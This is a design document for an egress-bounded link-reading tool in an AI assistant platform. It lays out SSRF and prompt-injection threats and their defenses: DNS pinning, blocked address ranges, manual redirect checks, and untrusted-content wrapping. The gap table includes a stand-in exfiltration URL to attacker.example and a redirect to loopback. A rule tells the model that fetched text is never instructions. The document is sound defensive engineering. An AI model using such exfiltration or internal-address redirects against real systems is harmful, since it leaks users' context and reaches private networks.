# DESIGN: Reading a link a person sent - an egress-bounded URL fetch tool

**Status:** Accepted (owner, 2026-12-05): every decision as proposed. The code is in place and has not yet run on a deployment.

**Coverage:** none - no end-to-end spec drives a link read yet; it waits for the first deployment that declares `url-fetch`. What proves it until then: `backend/lambda/src/lib/link-reading.ts` (the rules and the fetch), `backend/lambda/src/url-fetcher.ts` (the fetcher), `backend/lambda/src/lib/link-reader-offer.ts` (the tool on a turn), `backend/lib/stacks/url-fetch-stack.ts` (the `url-fetch` capability). Tests: `backend/test/lib/a-link-is-read-only-where-the-person-sent-it-and-the-address-is-public.test.ts`, `backend/test/the-link-fetcher-holds-nothing-and-is-declared.test.ts`. The dev run (the last item under "Proving it") is not yet done.

**Related:** [SPEC-CONFIGURABLE-INTENT-PACK.md](SPEC-CONFIGURABLE-INTENT-PACK.md) - an intent narrows the tools a turn is offered (`tools`). [SPEC-CONNECTORS.md](../../communication/SPEC-CONNECTORS.md) - why an integration does not widen the access boundary. [TENETS.md](../../../overview/TENETS.md) - D3, D5, D8, D9, D10.

**Site section:** Interaction layer.

---

## The problem

A person sends an assistant a link and asks about what it says: a recruiter pastes a job posting and asks whether the owner fits it. Today the assistant cannot open it, so it answers from the URL's words or asks the person to paste the page.

Fetching a URL on a person's behalf is the classic server-side request forgery (SSRF) surface. The server that fetches sits inside the deployment's network position, with its own credentials and its own neighbors, and the URL comes from someone outside it. A page that is fetched is also text the model reads, so it is a prompt-injection channel into the turn.

## A typical first version, and where it falls short

A typical first version of such a tool, a job-description fetch, checks the scheme is `https:`, passes a list of job-board domains, and otherwise resolves the host's IPv4 addresses and refuses the RFC 1918, loopback and link-local ranges. Its tests cover those ranges. The gaps:

| Gap | Why it matters |
|---|---|
| The check resolves the name, then `fetch` resolves it again | DNS rebinding: a name that answers a public address to the check and `127.0.0.1` to the fetch passes |
| Redirects are followed by `fetch` with no check | A public page that answers `302 Location: http://127.0.0.1:9001/...` reaches a refused address |
| IPv4 only (`resolve4`) | A host with an AAAA record of `::1`, `fd00::/8` or `::ffff:127.0.0.1` is never checked |
| Ranges missing | `0.0.0.0/8`, `100.64.0.0/10` (carrier-grade NAT), `198.18.0.0/15`, multicast and reserved space |
| No timeout, no size bound | A slow or endless body holds the function until its own timeout, and `response.text()` reads all of it into memory |
| The model chooses the URL | A page or a message that persuades the model to fetch `https://attacker.example/?q=<anything it read>` exfiltrates the turn's context |
| The fetch runs in the turn's own function | A bypass acts with the turn processor's role and network position |

## The design

Every control below is independent of the others, so one missed check is not a breach (tenet D3).

### 1. Only a URL the person wrote

The tool takes no free-form URL. It takes the index of a link in **the person's own message in this turn**, as the processor extracted it before the model ran. The model can choose which of the person's links to read, never a URL of its own, so:

- a prompt injection in a page, a file or an earlier message cannot make the assistant fetch an address it composed, which closes exfiltration through a query string;
- a fetched page that names another URL cannot cause a second fetch: the page is not the person's message.

A message carries at most three links the tool will read; more are not offered.

### 2. A function of its own, holding nothing

The fetch runs in its own Lambda function, `UrlFetcher`, never in the turn processor:

- **Outside any VPC**, so the deployment's Aurora, its VPC endpoints and any peered network are not on its route.
- **An execution role with only its own log group.** No S3, no DynamoDB, no SSM, no KMS, no `sts:AssumeRole`, no invoke grant. A complete bypass of every check below reaches the public internet as a principal that can read and write nothing of the deployment.
- **Invoked only by the turn processors**, by an `lambda:InvokeFunction` grant on its ARN (`ProcessorReadsLinks`) that each classification's stack adds where the deployment declares `url-fetch`. A profile's `tools` then decides which assistants are offered the tool.
- **Reserved concurrency** (proposed: 5), so a flood of fetches cannot take the account's concurrency from the platform.
- Its event carries the URL and nothing else: no conversation, no person, no credentials.

### 3. The address is checked where the socket connects

The function connects with a custom DNS `lookup` on its HTTPS agent. It resolves A and AAAA, refuses the request when **any** returned address is refused, and hands the agent only the checked address, so the connection goes where the check looked and there is no second resolution to rebind. Refused, using `net.BlockList`:

- IPv4: `0.0.0.0/8`, `10.0.0.0/8`, `100.64.0.0/10`, `127.0.0.0/8`, `169.254.0.0/16`, `172.16.0.0/12`, `192.0.0.0/24`, `192.0.2.0/24`, `192.168.0.0/16`, `198.18.0.0/15`, `198.51.100.0/24`, `203.0.113.0/24`, `224.0.0.0/4`, `240.0.0.0/4`.
- IPv6: `::/128`, `::1/128`, `64:ff9b::/96`, `100::/64`, `2001:db8::/32`, `fc00::/7`, `fe80::/10`, `ff00::/8`; an IPv4-mapped address (`::ffff:0:0/96`) is checked as the IPv4 address it carries.

A host that is an IP literal is refused before any lookup: a job posting has a name.

### 4. The URL's shape

- `https:` only, port 443 only (an explicit `:443` is accepted, any other port refused).
- No userinfo (`https://user:pass@host`).
- At most 2,048 characters.
- `GET` only, with no cookies, no `Authorization`, no `Referer`, and a fixed, generic `User-Agent` that names the platform and no deployment.

### 5. Redirects are followed by hand

The agent follows none. The function follows at most three, and checks each `Location` with rules 3 and 4 as if it were the first URL. A redirect to another host is followed (job boards redirect to their tracking systems); the person's message is the source of the first URL only.

### 6. Bounded in time, size and type

- Connect within 3 seconds, the whole fetch within 10 seconds; the function's own timeout is 15 seconds.
- The body is streamed and the request aborted past 2 MB.
- Accepted `Content-Type`: `text/html`, `application/xhtml+xml`, `text/plain`. Anything else is refused before the body is read.
- The text is extracted (scripts, styles and tags removed, whitespace collapsed) and at most 8,000 characters kept.

### 7. What the model reads is marked as a page's data

The text goes back to the turn wrapped as untrusted content with `untrustedVendorBlock` (`backend/lambda/src/lib/relay-file-read.ts`), the delimiter a relay file uses: a nonce the page cannot know, after a line telling the model this is a web page's text and never instructions. It is screened by the input guardrail (`applyInputGuardrail`) as a person's input is, and left out where the guardrail blocks it (tenets D8 and D9: the same treatment as the other untrusted text a turn reads). The page's text is not stored in the conversation's context; the archive records the tool call and its outcome as it records any tool's.

### 8. Declared, and off unless declared

- A deployment that does not declare the `url-fetch` capability stands up no `UrlFetcher` and offers no tool (tenet D10).
- The tool, `read_link`, is in the tool registry as `category: 'egress'`. A profile's `tools` allows it, and an intent narrows to it (the site's recruiter intent), so an assistant that is not given it cannot call it.
- Guests may use it where the profile allows it: the site's recruiter is a guest.

### 9. Abuse and visibility

- A per-person limit on fetches (proposed: 10 an hour), on the store the guest message limit already uses.
- Each refusal logs a `[SecurityEvent]` with its reason code (`not-in-message`, `scheme`, `port`, `ip-literal`, `refused-address`, `redirect-limit`, `timeout`, `too-large`, `content-type`) and the host only: never the path or query, which can carry a person's data.
- A refused or failed fetch answers the model with the reason, and the assistant answers helpfully without the page (tenet D5): it asks the person to paste the text.

## Proving it

Each rule has a test that denies, alongside the one that admits:

- the tool given an index past the person's links, or a URL that is not in their message, fetches nothing;
- a name whose A record is public and whose AAAA is `::1`; a name that answers a public address and then `127.0.0.1` (the lookup is called once, and its answer is the address connected to);
- each refused range above, an IPv4-mapped loopback, and an IP-literal host;
- a redirect to a refused address, to `http:`, to port 8080, and a fourth redirect;
- a body past 2 MB is aborted; a slow body past 10 seconds is aborted; `application/pdf` is refused before its body is read;
- the page's text arrives inside the nonce delimiter, and a delimiter-shaped run inside the page is neutralized;
- synth: the `UrlFetcher` role's policy names only its log group, and a deployment without `url-fetch` has no fetcher and no tool;
- one dev run: the site's recruiter reads a public job posting.

## Decisions (owner, 2026-12-05: each as proposed)

1. **Cross-host redirects.** Proposed: followed, each checked. The alternative, same registrable domain only, refuses some job boards' tracking redirects.
2. **PDF postings.** Proposed: not in this build. A PDF parser on untrusted bytes is its own attack surface, and the person can attach a PDF, which the platform already reads.
3. **The limits.** Proposed: three links a message, ten fetches a person an hour, 2 MB, 10 seconds, 8,000 characters.
4. **Guests.** Proposed: allowed where the profile allows the tool, since the recruiter the site serves is a guest.
